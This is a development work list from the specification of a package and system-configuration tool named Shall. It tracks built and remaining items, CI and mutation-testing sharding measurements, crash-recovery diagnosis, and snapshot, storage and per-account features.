# Part III — The work

*[Shall v7](../SPEC.md) — the map is there; this is one part of it.*

## What is left to build — the ordered list (re-derived from `src/`, 2026-07-26)

**This is the single view of remaining work, in the order to build it.** Every decision it
depends on is ruled. **As of 2026-08-16 `decisions.md` holds no open question at all** — the last
two, `J2` (a `setting:` is never read back) and `J3` (which client of a shared package database a
row should name), were ruled and shipped that day, and `J4` is HALF RULED with its built half
recorded. Counted rather than typed: `scripts/decision-count.sh --check`. Detail for each item is
in its Phase section below; this list is the sequence, not the spec.

> **The previous version of this list was written from the session record and was wrong about
> six of its eleven near-term items**, all in the same direction: it listed as unbuilt work that
> had already shipped. **K2** (`51bd3b1`), **7c** (`ed0d996`), **7d** (`2060d4b`), **7n** (`c7dea64`)
> and **7o** (`ca9466b`) were all committed on 2026-07-24 — *before* that list was written on
> 2026-07-26 — and **T6** was sitting finished in the working tree. Two more were listed as
> wholly unbuilt when they are half built (`7e`, `U31`). **That record was 52 commits behind
> when it was consulted**, and a list derived from a stale source is stale however carefully it
> is reasoned. Every line below is re-derived from the tree by grep, with the file that proves it
> named; **rule 9 applies to a build list exactly as it applies to a ✅.**

**Where the frontier is.** Phases 0–6 are built and the container matrix
(ubuntu/fedora/arch/alpine/tools) is green, run for real. **The flagship VI.0 bug (S24/S25 —
interrupted-install recovery removed a package past the guard) is FIXED** (session 2026-07-23,
sixteenth). **Phase 7 and the whole U-series backlog are built (session 2026-07-27):** Tiers 2–4
are DONE. **The two items that were open are now cleared to build (owner decision session
2026-07-26): D5 and U27's "built-ins become snapshot rows" half are BUILT NOW and validated on the
real machine afterwards** — neither is held back for hardware any more. D5's live `dpkg -i`/`rpm -i`
run and the Linux snapshot providers' live restore are the box's job; everything else (argv,
lock, dedup, the typed-placeholder Windows row) is built and unit-tested here. Nothing else in the
register is unbuilt.

**Order is by dependency and blast radius, not size** — the safe, additive, foundational work
first; the two things that can destroy data or leak a secret (storage removal, secret providers)
last, after the mechanism they ride is proven.

### Tier 0 — what stands between this tree and a release (added by the 2026-07-26 assessment)

**The register is at zero unbuilt items and that is not the same as ready.** These are not
features and none of them is a decision; they are the things a first user would hit. Ordered by
what blocks the next one.

0a. ~~**S33 — make CI green.** One test (`tests/feature_logic_tests.rs:90`) commits to a temp git
    repo and unwraps, so the suite passes only where a global git identity exists.~~ **FIXED
    (2026-07-26).** `TestKernel::new` and `git.rs`'s test gate now set `GIT_AUTHOR_*`/
    `GIT_COMMITTER_*` and point `GIT_CONFIG_GLOBAL`/`GIT_CONFIG_SYSTEM` at absent paths, so no
    test reads the host's `~/.gitconfig` at all — the identity *and* a host that signs every
    commit. Set once per binary rather than per test, because a step each test must remember is
    the step the next test forgets, which is how this one was written. `identify()` and its
    three call sites are gone.
0b. ~~**Run `tools` and `gentoo` in CI on a schedule, not only on dispatch.**~~ **DONE
    2026-07-26.** Both run on a nightly `schedule:` as well as dispatch. `fedora`/`dnf` also
    joined the per-push matrix, which had been running ubuntu/alpine/arch while
    `docker/integration/run.sh` swept five images locally — so CI had been narrower than the
    thing a developer runs by hand, which is the wrong way round.
0c. **Close the live-validation gap on the destructive effectors**, in this order, because each
    is a path where being wrong costs a filesystem: btrfs restore, then zfs/lvm, then D5's
    `dpkg -i`/`rpm -U` handoff, then U30 storage removal.
    **Two of those four have run, as of 2026-08-18, and the sentence that said none had was
    stale for eighteen days.** `zfs/lvm` and `U30 storage removal` are the same run: the
    `storage` leg creates a btrfs subvolume, an LVM logical volume and a ZFS dataset on
    loopback devices, and **destroys each one through Shall and asserts it is gone**
    (CI 32132445664 for the zfs half; btrfs and lvm since 2026-07-31). What remains is
    `btrfs restore`, D5's local-file handoff, and the half of U30 nothing has touched:
    **a storage object marked protected, in front of a real destroy, watching the guard
    refuse.** That last one is not argv-testable — a refusal that never reaches a manager
    has no argv — so it is the only item here whose only possible proof is a live run.
0d. ~~**`helm` cannot remove what it installs** — install takes a URL, uninstall takes a name.~~
    **FIXED (2026-07-26), ruled as U39.** The name is the identity and the URL is an option:
    `helm:diff@url=…`. `ManagerConfig::install_source_option` carries the key, a line without it
    is refused with the fix in the message, and both harnesses now run helm's full
    install → list → remove lifecycle where they previously named it as an open bug and skipped
    it. Neither of the two options this item offered was taken: recording the name at install
    time keeps a broken declaration working, and dropping `remove` keeps a package Shall can
    install and never undo.
0c-bis. ~~**Sweep every option against Q21** — change it after the install and confirm the
    machine changes.~~ **ENUMERATED 2026-08-11; nine converge, and the other fifteen now say
    what they do instead.** Nine were audited one at a time — `@quota`, `@size`, `@mount`,
    `@mount_options` (Q19), `@classic` (Q20), `@shim` and `@sandbox` (G-1, V.111), `@version` and
    `@channel` — and the remaining fifteen keys in `PACKAGE_OPTION_KEYS` had never been asked the
    question at all. `tests/grade6_option_edit_reaches_the_machine_tests.rs` is now table-driven
    **over that constant**, so every key declares where its value ends up: `Converges` (the
    planner's drift check or a desugared resource), `Resolution`, `EveryRun`, `Permission`, or
    `InstallTime` — the last being an honest confession, under a ceiling of six that may fall and
    never rise. Key 25 fails the suite until it answers.

    Running it found the thing the one-at-a-time audit could not: **`@hold=true` was inert.** It
    is in `PACKAGE_OPTION_KEYS`, `validate_package` refuses it beside `@version` as a
    contradiction, II.2 documents it — and the only writer of the held set was the imperative
    `shall hold`, so a manifest line carrying it parsed, validated, and did nothing whatsoever.
    There were **four** readers of the hold set, not the two anybody found by grepping
    `is_held`: `upgrade --security` copied the ledger into a closure of its own; the
    "holds are not enforced by a native whole-system upgrade" note counted the ledger; and
    `shall hold` with no arguments listed it. `app::holds::Holds` is the union, and
    `nothing_outside_the_union_reads_the_hold_ledger` fails per call site rather than per file —
    which is what let two of the four through the first time. Method and the four-step
    drive are in `GRADER.md` §3.5; the obligation is Q21.

0e. **Cut a version.** `0.1.0`, no tags, `CHANGELOG` still `[Unreleased]`, and `install.sh`
    does `cargo install --git` from `HEAD` — so there is no artifact to install and nothing to
    roll back *to*. The tag-triggered release job in `ci.yml` exists and has never fired.

    **Half of why it never fired was not the missing tag** (found 2026-08-11). `ci.yml`'s `on:`
    block listened to `push: branches: [main]` and to nothing else, so a `v*` tag push did not
    start the workflow at all — the release job's `if:` was gated on a ref the workflow could
    never be running under. Two `CHANGELOG` entries had named a release and neither was
    published, and the second one opens by describing the first one's failure. `tags: [ 'v*' ]`

0f. **Kill the 30 survivors in the `the sync engine` mutation shard** (added 2026-08-24; the
    nightly has been red on this row since at least dispatch 32616561555 of 2026-08-23). Run
    32688340542, job 97317397213: **73 mutants, 30 MISSED**, every one in
    `src/app/sync/mod.rs` against origin/main at `400dd8d`. There is no exemption mechanism on
    this gate by design (`cargo mutants --file … --shard … -- --no-fail-fast`, no config), so
    each survivor leaves only two ways: a test that dies without it, or code that makes the
    mutant unrepresentable. Triage from the run log, by cluster:

    - `narration_for` Rebuild arm (:67), `events()` → Default (:158), `what_to_do_about` →
      empty/xyzzy (:1639): message-building functions with no assertion reading them. Kill by
      asserting the rendered text where the existing UI tests live.
    - `PurgeUndeclared` match arm deleted in `SyncEngine::sync` (:252) and
      `execute_transaction` `+=`→`*=` (:826): budget/counter semantics — the same family as the
      ledger tests under `tests/grader_*`. A purge whose count is wrong must fail somewhere.
    - `rebuild_kernel_modules` ×4 (:442–461): the `cfg!(linux)`/dry-run gate and the whole-body
      → `Ok(())`. On the ubuntu runner `cfg!(linux)` is true, so the dry-run arm and the dkms
      path are both reachable from an integration test through `SyncEngine::sync` with a
      kernel-named install and a mock executor (dkms answers via mock; assert a dry run runs no
      `dkms autoinstall`, and a real one does).
    - `declared_health_checks` → vec![] (:514), `require_health_commands_approved` → Ok(()) /
      delete ! (:562, :583), `probe_ok` → true (:671): the U31 health-check approval chain.
      Tests belong beside whichever file already asserts ledger gating for hooks
      (`hook_reentrancy_tests` / `a_silenced_advisory_says_why_tests` pattern).
    - `prune_snapshots_after_sync` ×4 (:693–702): prune skipped when report empty vs not, and
      its Err arm swallowed. Needs a sync-with-snapshot-provider fixture asserting prune ran
      once for non-empty reports and that a failed prune is visible.
    - heal's `TransactionConfig` field deletions ×3 (:1371–1373) and the heal-region `!`/`||`
      mutants ×10 (:1531–1589): these assert recovery's posture — no rollback, continue past
      failure, concurrency cap, and the interrupted-entry filters. The harness already exists:
      `tests/an_orphan_of_a_killed_run_is_taken_back_tests.rs` drives `heal` end to end. One
      test per posture, seeded from that file's journal helpers.

    The sibling row added the same day — `the batch narrowing` — failed with NO step logs on
    2026-08-24 (job 97317397287: steps never executed), which was infrastructure-shaped, not code,
    and the instruction was to re-dispatch rather than touch it. **It repeated, and the suspicion
    is now a measurement (#190):** the nightly `44030863803` carries the annotation *"The hosted
    runner lost communication with the server"* at minute 115 of `--shard 0/1`, with a second
    occurrence at 126 minutes the night before and both log blobs missing. Not the mutant count —
    `cargo mutants --list` puts 43 here, fewer than `datalock` (48) or `sync engine` (78), which
    finish; it is the cost per mutant, and `-j2` on a four-core runner is what starves it.
    **Two shards was not enough, and the night that proved it also disproved the wall-clock
    theory:** `0/2` finished and `1/2` died at **74 minutes**, while `the error vocabulary`
    (41 min) and `the transaction 4/4` (84 min) both finished on the same runner image. The local
    reproduction from that commit is what settles what the work costs — 21 mutants, **8 caught, 0
    missed, 0 timeouts** in 65 minutes, ~1.1 GB resident for one suite plus a `rustc` beside it,
    so nothing hangs and nothing leaks; it is simply a long, heavy leg that a hosted runner gives
    out under at some duration between 41 and 84 minutes. The row is therefore **`0/4` … `3/4`,
    11 + 11 + 11 + 10 = 43** (~40 minutes each), which is under the 41-minute leg that has never
    died. **Four was not enough either, and the four shards measured why the number cannot be
    reasoned about from a count:** `0/4` finished green at 47 minutes and `1/4` at 38, while
    `2/4` died at 72 with the same annotation and `3/4` was cancelled at 33. Same mutant count in
    each — so the cost varies with *which* mutant, because the expensive ones are the ones that
    fail many tests and run the suite again per retry. An eleven-mutant shard is therefore 38
    minutes or 72, depending on who is in it. Eight shards was the next attempt and it produced
    the measurement that settles it, because for the first time one split produced both outcomes:
    **six of eight finished in 10 to 29 minutes and two died at 59 and 62.** The difference is
    duration and the rate is ~10 minutes per mutant — rebuild `shall` and `suite`, then the whole
    170s suite under `-j2` — so six mutants is an hour and four is forty minutes. The row is now
    **`0/11` … `10/11`, four mutants each (4×10 + 3 = 43)**: nine answered in 10–29 minutes, one
    died at 56 and one was cancelled at 11. Two things that night settled:

    **The cost is the rebuild, not the test run.** `--no-fail-fast` was removed on the theory that
    a mutant breaking two hundred tests paid for two hundred; the shard that died took **56
    minutes against 61** the night before — no change. Per mutant it is a rebuild of `shall` and
    `suite` plus the whole suite under `-j2`, about **14 minutes**, and that is what sizes a shard.

    **A lost or cancelled job is not a measurement**, and it can happen at 11 minutes. Hence
    **`0/22` … `21/22`, two or three mutants each** — the shard count is fixed and the file's
    mutant count is not restated anywhere, because this line said 43 while `batch.rs` held 49, and
    cargo-mutants divides whatever it is handed, so only the sentence was wrong — with
    `gh run rerun <id> --failed` as the answer when a shard is still lost: it costs the shard, not
    the night.

    **Then the runner's own annotation gave the cause, and it was not the shard.** Every lost-runner
    message in this leg reads *"…terminates the runner process, **starves it for CPU/Memory**, or
    blocks its net…"*. `-j2` started two mutation workers, each building the crate and then running
    the whole 3,300-test nextest suite at nextest's default parallelism — on a four-core runner. A
    two-mutant shard failed at 54 and 61 minutes with no log; two-mutant shards also finished in 7
    to 29. **`-j1`** helped and was not the fix the leg needed.
    **What the leg finally measured, and what it cost to learn:** with `-j1` and the same
    session's shards, 18 of 22 answered and **three came back with real verdicts instead of an
    exit** — three survivors, each one a real gap or an honest equivalent (the narrowing's
    single-member guard, and a comparison in the split point that no correct arithmetic could make
    false). That is the leg working. What was left was three shards dying at **56 to 60 minutes**,
    and the arithmetic is the diagnosis: `--timeout-multiplier 2` derives the per-mutant ceiling
    from the *unmutated* suite, which is about fifteen minutes on a four-core runner, so the
    ceiling came out at thirty minutes per mutant — two mutants, one hour, and a runner that was
    growing the loop's memory the whole time. **A ceiling derived from a baseline cannot bound a
    hang.** The loop itself had to stop being reachable: `narrow_batch` now refuses a split point
    that is not inside its range, as an `assert!` rather than a report, because no correct answer
    reaches it and a mutant that does must fail in the first test that narrows. Measured with
    `midpoint -> Some(0)`: eight tests fail in 0.64s. It costs no equivalent survivors, because
    cargo-mutants generates no mutants inside an `assert!` (49 before and after).
    With that, the batch leg is **22 of 22 green** (`44302180799`), the first night it has ever
    answered in full. Two corrections to what this paragraph first
    said: the split is eight and not two, and
    **the artifact condition was never the gap.** `!cancelled()` already uploaded on a *failing*
    shard — `mutants-out-datalock` is in run `44006078594`, whose data-lock shard failed with five
    survivors — and `always()` does not help where the evidence was actually missing: nothing runs
    after a *lost* runner (no `mutants-out-batch-2` on the first `always()` night), and a
    *cancelled job* skips its remaining steps whatever their condition (`batch 4/4` in
    `44100087004`, cancelled at 32 minutes, artifact step `skipped`). `always()` stays because it
    is a superset — it covers a *run* cancelled while the runner is alive, which is unproven here
    — but the real fix for both dead cases is that the leg has to finish inside what a runner
    survives, which is what the sharding does.
    And the trigger story is the release job's other half: **`tags: [ 'v*' ]` is now on the
    trigger**, so a tag push actually starts the workflow, and the tag itself is still the owner's
    to push — `readme.md` says so at the install command until it happens.
0f. **macOS is exercised nightly, and four things on it are still unproven.** *(Corrected
    2026-11-08: this line said the platform had never been exercised at all, which was true when
    it was written and had been false for months — the job has run every night since 2026-07-26 and is
    green on `42429598163` (`22eac0f6`), with `brew`/`wget` driven for real. A ledger that says a
    platform is untested when it is tested nightly is the same defect as one that says a blocker
    is unbuildable: it changes what the next worker picks up. Filed and fixed as #137.)*
    **Scheduled 2026-07-26:** a `macos-native` job runs `scripts/integration-windows.sh brew wget`
    on `macos-latest`, nightly — the first execution `release-check.sh`'s Darwin branch will ever
    have had. Nightly rather than per-push on purpose: it had never run, and a never-run job on
    the push gate gets disabled rather than fixed. **Promote it once it has been green a few
    nights**, which it now has been. **Also done, and it needs no Mac:** the OS-native registrars were
    `#[cfg(target_os = …)]`, so `mas`/`macports` argv only existed on a Mac; they compile
    everywhere now (registration still gated, at runtime) and a test asserts the program and the
    verbs for 26 backends on every host. It found **S35** immediately — `macports` invoked a
    `macports` binary no Mac ships. **Still unproven:** mas, macports' live lifecycle, the
    create-only APFS provider, launchd. "Builds on macOS in CI" still reads as support and still
    is not — but the macOS column has now caught two real bugs (S34, S35), which is two more than
    it had.

0g. **The sync after a crash does not converge** (`#135`, filed 2026-11-07 off nightly run
    `42361477256`, HEAD `d2574408`). This is the only red left on the `tools` and `void` legs.
    - `Integration (tools, nightly)`, job `128370605253`: `crash/midway` left 3 operations open and
      2 of 3 canaries on disk; `heal` recovered them, every canary the crash left was under
      management, and the next sync still did not install `dos2unix`.
    - `Integration (void)`, job `128370605102`: `crash/completed` left 3 operations closed and 2 of
      3 canaries on disk; the convergence sync's own plan printed `Installs: 1` and
      `✓ [xbps] perl` — the missing `pv` was not in the plan at all.

    The plan output is the evidence that this is not an install that failed: the missing declared
    package was never scheduled. The candidates are the planner's manager listing after the crash,
    a model that lost the declaration, and `heal`'s ownership claim being read as "installed"; the
    issue carries them and the proposed hermetic fixture. **Do not soften check (5)**: the machine
    is missing declared software and the next sync says it converged. The section's other
    iterations pass on both legs, so this is one window, not recovery in general.

    **Status 2026-11-08: DIAGNOSED AND BUILT — the xbps lister read a database row as an
    installation.** The convergence plan's missing `pv` was the whole diagnosis: the planner asks
    the manager, and the manager said yes. `xbps-query -l` lists the package *database*, and every
    row opens with a two-character state (`ii` installed, `uu` registered-but-unpacked, `hr`
    half-removed, `??` unknown). xbps's own `lib/transaction_commit.c` unpacks, **registers as
    UNPACKED**, writes the database, and only then configures — so a kill leaves a row for a
    package that is not usable, and the reader took the first token that parsed as a pkgver and
    never read the word. Rule **II.74**, reason **V.224**, ruling **C10**.

    Built: `parse_xbps_list` now reads the state (`XBPS_STATE_WORDS`, exhaustive like
    `DPKG_STATUS_WORDS`), a row read and dropped for its state is an answer rather than an
    unrecognised shape, and the `-m` bare-pkgver listing still reads as installed. The container
    harness's own witness was the family's second site: `canary_manager_state` asked
    `xbps-query <pkg>`, which answers from the repository index whether or not anything is
    installed, so it could not disagree with the product; it now reads `-l` and prints the state
    word itself (`pv=off:hr` is the diagnosis, `pv=off:absent` is not).

    The failing test was watched first: `a_state_word_decides_whether_a_row_is_installed` reported
    `["bash", "pv", "ncdu", "mystery"]` against `["bash"]` before the fix. The `tools` half
    (apt, `crash/midway`) is **not** claimed by this: dpkg's status reader already excludes
    `unpacked`, both local 2-of-3 repros converged, and the section now prints the manager's word
    and the sync's rc — the next 2-of-3 kill is what separates "the manager said unpacked" from
    "the sync exited non-zero", which the 2026-11-07 log could not tell apart.

### Tier 1 — small ruled fixes (additive, low-risk, clears the register backlog)

1. ~~**D5** — `github:`/`web:` may install a file (a `.deb` to `dpkg`); the lock records the
   installing backend, and that backend owns removal, upgrade and dedup (`check` never double-counts).~~
   **BUILT (session 2026-07-26).** One shared `backends/artifact/system_pkg.rs` builds the handoff
   argv (`dpkg -i` / `rpm -U --replacepkgs`, `dpkg -r` / `rpm -e`, and the `dpkg-deb`/`rpm -qp` name
   read); `github.rs` and `web.rs` both branch a `.deb`/`.rpm` to it and record `installed_by` +
   `system_package` in the lock (github) / state (web). `installable_here` gates the handoff on the
   manager existing, so a machine without it falls through to download-only. Dedup/deference ride the
   existing per-backend ownership: `Queryable::owned_system_packages` (default none, overridden by
   github/web) feeds `installed_but_undeclared` and `adopt`'s discovery, which subtract those names —
   so `check` does not double-count and `purge-undeclared` defers to the recorded installer. Unit-tested
   (argv, lock TOML round-trip, `system_packages()` accessor, installer gating). **Only the live
   `dpkg -i`/`rpm -U` round-trip is deferred to a real apt/rpm box** — the same hardware boundary
   btrfs/zfs restore sits behind. `rpm -U` (not the ruling's literal `rpm -i`) because `-i` refuses an
   already-installed package and the installer must own the upgrade; the argv builder records why.

**Done since this list was last written, and struck from it:**

- ~~**D3b** — download-only artifacts.~~ **BUILT** (session 2026-07-26; `ArtifactOptions.download_only`,
  `@download_only` refused off download backends, and the github default-when-uninstallable path in
  `github.rs`; web/appimage skip the deploy step). Still removed when the line goes.
- ~~**K4** — `clean_cache_on_remove` + cache pointer + common-location search.~~ **BUILT**
  (`config::{clean_cache_on_remove, cache_dirs}`, `model/cache.rs` — exact-name match, regular
  files only, bounded depth; wired into github/web/appimage remove).
- ~~**D13** — channel change refreshes in place; a downgrade is named.~~ **BUILT** (snap `info`
  reads `tracking:`, planner detects a readable channel change, `snap install` switches in place via
  `snap refresh --channel=`, a downgrade named loudly). Scope: snap wired; flatpak stays inert
  (readable-only check, so no refresh loop) until its channel is parsed.

**Earlier, and struck from it:**

- ~~**K2** — a bare `shall rebuild` warns loudly, then rebuilds all.~~ **BUILT** (`51bd3b1`;
  `main.rs:712`, `app/rebuild.rs:14`). The old `bail` is gone. II.11b and V.49 now carry the ruling.
- ~~**T6** — the per-line `@backup=no` opt-out.~~ **BUILT and committed** (session 2026-07-26;
  `backends/link.rs::wants_backup`, `LINK_OPTION_KEYS`, test `backup_no_opts_a_single_line_out_of_the_backup`).

### Tier 2 — Phase-7 parity: DONE

5. ~~**7e** — `setting:` everywhere.~~ **BUILT** (session 2026-07-26). K17's adapter table +
   U19's `@scope` were already there; this added the **Windows registry** row
   (`setting_stores.toml`, HKCU/HKLM folded into the argv so `@scope` picks the hive, `already_set`
   understands `reg query`'s verbose output for idempotency — verified against a real Win11 host).
   **KDE, COSMIC and Hyprland are ruled, in the table's own comments:** KDE needs three-part
   addressing (file+group+key) the two-part `SCHEMA/KEY` model cannot express yet; COSMIC is a file
   tree, not a command store; **Hyprland is NOT a `setting:`** — its truth is a text file `link:`
   already owns. So the mechanism is complete and open; the two remaining stores need address-model
   work (recorded), not a row.

**Done since this list was last written, and struck from it:**

- ~~**7c** — backend bootstrap.~~ **BUILT** (`ed0d996`; `model/bootstrap.rs`,
  `App::offer_bootstrap` at `main.rs:577`, `adapters/bootstrap.toml` through the II.12 ledger).
- ~~**7d** — `sync --locked` / default-to-recorded-version (U11).~~ **BUILT** (`2060d4b`), and
  generalised past the question asked: `sync` itself defaults to the recorded version, `watch`
  inherits it, and moving forward is `--upgrade`.
- ~~**7m** — the exit-code table (U21).~~ **BUILT** (`ed0d996`, `8837042`): every guard refusal is
  `Error::Refused` → exit 3, from one place.
- ~~**7n** — the dotfiles directory (U22–U25).~~ **BUILT** (`c7dea64`; `model/dotfiles.rs`,
  `Statement::Dotfiles`, `App::plan_dotfiles`).
- ~~**7o** — `firewall:` (N1–N7).~~ **BUILT** (`ca9466b`; `backends/firewall.rs`,
  `firewall_adapters.toml` with `ufw`/`firewalld`/`windows-defender` as rows, `model/firewall.rs`).

### Tier 3 — declared providers (Phase 7p): DONE except U27's built-ins-as-rows (now cleared to build)

**The whole tier is built (session 2026-07-27). The snapshot layer is data (U27), priority
chooses among providers (U28), APFS is the macOS net (U29), init systems are data (U36), storage
objects are a guarded family (U30), and secret decryption opens to declared providers (U38). The
one remaining part — U27's "built-ins become rows too" half — is CLEARED TO BUILD by the owner
decision session 2026-07-26 (Option A), no longer parked. See item 6 below for exactly what to
build and what is deferred to hardware.**

6. ~~**U27 — the provider mechanism, built-ins-as-rows half.**~~ **BUILT (session 2026-07-26).**
   The hardcoded `Vec` at `core/snapshot.rs` is gone. The built-in providers are rows in
   `src/core/snapshot_builtins.toml` (btrfs, timeshift, apfs, windows-restore, then zfs),
   compiled in via `include_str!` and read through the same `ConfigSnapshotProvider` loader a
   user's `adapters/snapshot.toml` row goes through — so the mechanism is proven by the shipped
   providers. The built-in file is **not** hook-ledger-gated (a first-party compiled-in asset;
   gating it would leave a fresh machine with no safety net until `shall lock` ran), the user's
   file still is and registers last, and zfs ships last among built-ins so btrfs wins on a machine
   with both (U28). `SnapshotProviderDef` gained `id_template` (Shall-named ids: btrfs/zfs),
   `create_id_pattern` (tool-named ids read from create output: timeshift/apfs), `detect_path`
   (btrfs's subvolume must be mounted), `list_needs_root` (timeshift), and `powershell` (windows).
   - **Windows System Restore is a row via typed placeholders** — `powershell = true`, and `{id}`
     is substituted only after `windows_sequence_number` parses it as a `u32` (`fill_ps`), so a
     crafted list id never reaches the elevated shell. SEC5's property holds by construction after
     the conversion. Tested here (`the_windows_row_substitutes_the_id_only_as_a_number`,
     `the_builtin_snapshot_defs_hold_their_invariants`); the label is the `SnapshotLabel` enum.
   - **lvm is the exemplar *user* row** (no universal origin volume), already supported by the
     loader and covered by `the_snapshot_provider_schema_parses` — not shipped as a built-in.
   - The **live restore** (zfs/lvm/btrfs) is the only part deferred to a Linux box with those
     filesystems — the same hardware boundary it has always sat behind.
   - `target-state.md`'s stale "NOT YET BUILT" note is rewritten: the vec it named is gone.
7. ~~**U36 — init systems** as `[[init]]` rows.~~ **BUILT** (session 2026-07-27;
   `backends/service.rs` is now a table over `init_providers.toml` + `adapters/init.toml`; the
   closed `enum InitSystem` is gone, a row register last, a row missing start/stop is refused).
8. ~~**U31 — the ledger half of user-declared health checks.**~~ **BUILT** (session 2026-07-26).
   A `Probe::Command` rides the II.12 ledger: `shall lock` approves every declared health command,
   and `sync` refuses before the change if any is unapproved (a check that cannot run is a failed
   check). Port probes run no code and are never gated. `hook_lock::health_id`,
   `SyncEngine::require_health_commands_approved`, `main::approve_health_checks`.
9. ~~**U37 — notifications**: documentation only.~~ **DONE** (session 2026-07-26; `readme.md` carries
   a copyable Slack/webhook `hooks/after_sync`, and the ruling that there is no `[[channel]]` block).
10. ~~**U26 — BSD backends** (FreeBSD `pkg`, OpenBSD `pkg_add`).~~ **BUILT** (session 2026-07-26;
    `register_pkg_freebsd`/`register_pkg_add_openbsd`, `parsers/bsd.rs`; needed `ManagerConfig.remove_binary`
    for OpenBSD's separate `pkg_delete`, which also opens separate-remove-binary to custom backends).
11. ~~**U28 — snapshot-provider priority list**~~ **BUILT** (session 2026-07-27; `config.snapshot_priority`,
    `SnapshotManager::choose` — first available in the declared order wins, empty keeps registration order).
12. ~~**U29 — macOS APFS provider**, declared create-only~~ **BUILT** (session 2026-07-27;
    `core/snapshot.rs::ApfsProvider` via `tmutil localsnapshot`, `NotFromRunningSystem` — a
    restore needs a recovery reboot, so claiming Live would be V.60).
13. ~~**U30 — storage objects** (zfs datasets, lvm volumes) as one family.~~ **BUILT** (session
    2026-07-27; `backends/storage.rs`, registered alongside btrfs). Being ordinary backends routes
    their filesystem-destroying `remove` through the normal guard — protectable, counted, previewed
    (V.80). Pure argv builders tested; the live zfs/lvm ops cannot run on this Windows host.
14. ~~**U38 — secret-decryption providers** (Vault/1Password/KMS/GPG).~~ **BUILT** (session
    2026-07-27; `[[secret]]` in `adapters/secret.toml`, `model::secret::SecretProvider`, wired into
    the existing decrypt path so the T-series rules are inherited). A provider that does not promise
    `stdout_only = true` is refused (V.81). age/sops stay built in. The gate/command logic is
    tested; a real decrypt is not exercisable here.

### Tier 4 — the language-power features (the "emacs-lisp power"): DONE

**All four are built (session 2026-07-27): `repl` (U34), user verbs (U35), module parameters
(U32), and generated declarations + the `exec:` amendment (U33).**

15. ~~**U32 — module parameters** (`param`, `use mod(x=y)`).~~ **BUILT** (session 2026-07-27;
    `Statement::Param`, `Use` gains args, `modules::expand_args` binds params before `when` and
    substitutes via the `$name` machinery; a missing required param is a loud error, V.78).
16. ~~**U35 — user-defined verbs**: safe composition of built-in verbs, ungated~~ **BUILT**
    (session 2026-07-27; a `[verbs]` table, `main::plan_user_verb`/`run_user_verb`,
    composition-only enforced). The arbitrary-command half rides U33's key + ledger.
17. ~~**U33 — generated declarations AND `exec:`-can-do-anything.**~~ **BUILT** (session
    2026-07-27). `generate:` off by default (`allow_generators`), ledger-approved, output through
    the guard/preview, a failed generator is a failed sync (V.79). The `exec:` half is the U4
    documentation amendment — exec's per-script ledger approval is already its gate, so no blanket
    key was added (it would break existing `exec:` lines).
18. ~~**U34 — `shall repl`**~~ **BUILT** (session 2026-07-27; `app/repl.rs` over the one resolver
    — `resolve_spec`, `eval_when`, `resolve_vars`/`resolve_model`; read-only, no locks).

### Tier 5 — the per-user home layer (U71, `PLAN.md` #71): BUILT, with the two-account rows unproven

19. ~~**U71 — a manifest can act for a named account.**~~ **BUILT (ruling 2026-09-20).** Two scoping
    forms — `use user:NAME { ... }` over the six statements that can mean something in another
    person's world, and `@user=` on a line — over one account value the machine reports
    (`core::account::Account`: `getpwnam_r` on Unix, `LookupAccountNameW` plus the account's
    `ProfileList` home on Windows). It carries the whole dependent axis at once, which is why it
    is one item and not six: `shim:` lands in that account's `~/.local/bin`; `setting:` runs *as*
    that account and is addressed `HKEY_USERS\<SID>` on Windows; `service:` takes its per-user
    argv from `init_providers.toml` as **data**, so systemd and launchd have the capability and
    openrc, sysvinit and `sc` refuse by name; `schedule:` writes a user unit or a LaunchAgent and
    refuses a named account on Windows, where `schtasks /Create /RU` needs that account's
    password. `dir:` is new: idempotent, path-resolved, mode and owner as convergence axes, and
    the extras ledger moves to **schema 2** so a `dir:` row can record whether Shall made the
    directory. Rule `II.63`, rationale `V.208`.

    **Exit — the clauses, and which of them something actually drives today:**

    - a `use user:` block carrying one of each of the six kinds parses, and each line comes out
      carrying that user; a seventh kind in the block is refused **at its own line**, and an
      inner `@user=` wins over the block's (`src/config/grammar/mod.rs`);
    - a `dir:` Shall created is recorded `shall-created` and undeclaring removes it; one the user
      made is recorded `pre-existing` and survives it; two directories keep two rows with two
      origins; a Shall-made one that has acquired contents is left alone, named, and **its row
      kept** so the next sync tries again; a schema-1 `locks/extras.toml` is refused by name and
      not rewritten (`tests/feature_logic_tests.rs`);
    - the ledger holds two rows for one name in two accounts, and removing one account's line
      drifts only that account's row; the teardown name carries the account through the codec
      that wrote it, and a row whose account cannot be read is refused rather than guessed at
      (`tests/two_accounts_are_two_resources_tests.rs`);
    - a `link:` and a `dir:` row carry no account, because their path already does;
    - a plain `link:`'s source keeps its uid and gid after a `@user=` sync, and an invalid
      `@mode=` is refused before a directory is created
      (`backends/link.rs`, `backends/dir.rs` unit tests).

    **The one clause in the rule that the hermetic suite now drives, named rather than assumed:**
    mode and owner as *convergence axes* — a `dir:` already present is re-chowned and re-chmodded
    when they differ, so an edited `@mode=` is work and not silence
    (`tests/resource_plan_family_tests.rs::a_directory_mode_edit_is_reported_and_then_converges`,
    over the plan/check pair rather than the unit's own `chmod`, so the axis is proven where a
    user meets it). The refusal and the creation receipt are covered by the unit tests. What the
    harness still does not drive is a second run against a real `dir:` on a real account.

    **What the exit does not reach, and the exit does not claim:** nothing here has run against a
    machine with two real accounts. `systemctl --user` reaching *another* account's user manager,
    `sudo -u` under the sessions a desktop actually has, a `LaunchAgent` firing as its owner, and
    the Windows refusals driving `schtasks` at all are the same hardware boundary the NixOS and
    btrfs rows sit behind, and the hermetic suite says so in the file's own header rather than
    asserting a cross-account action it cannot perform. A capability this platform lacks is a
    **refusal at apply**, never a parse failure, precisely so one shared Linux manifest still
    parses everywhere; that half is proven on any host.

### Tier 38 — a child Shall only waits on is not a core (`PLAN.md` #111): BUILT

**The issue was a budget question, and its first step was to measure — so the measurement is where
this started.** `max_parallel` defaults to `available_parallelism()`, which is right for work that
ends in a CPU, and it was also bounding every fan-out whose children are managers being *asked* a
question. On the two CI runners `available_parallelism()` is **2**, so `shall sbom` asked its seven
children two at a time: **four waves, 5.23 s of child time inside 4.25 s of wall clock**, and the
`#107` width verdict had just given up the reading that would have shown it — both a two-wide run
on a two-slot host and a two-wide run on a sixteen-slot budget read as *unmeasured*.

**Measured over mock managers, because the numbers have to be the fan-out's and not this host's.**
Seven managers, 120 ms each, the same `Counting` layer the width gate uses (so the second column is
a count, not a clock reading):

```text
seven managers, 120 ms each   wall     width   waves
two slots   (the old number)  490 ms   2       4
sixteen slots                 122 ms   7       1
```

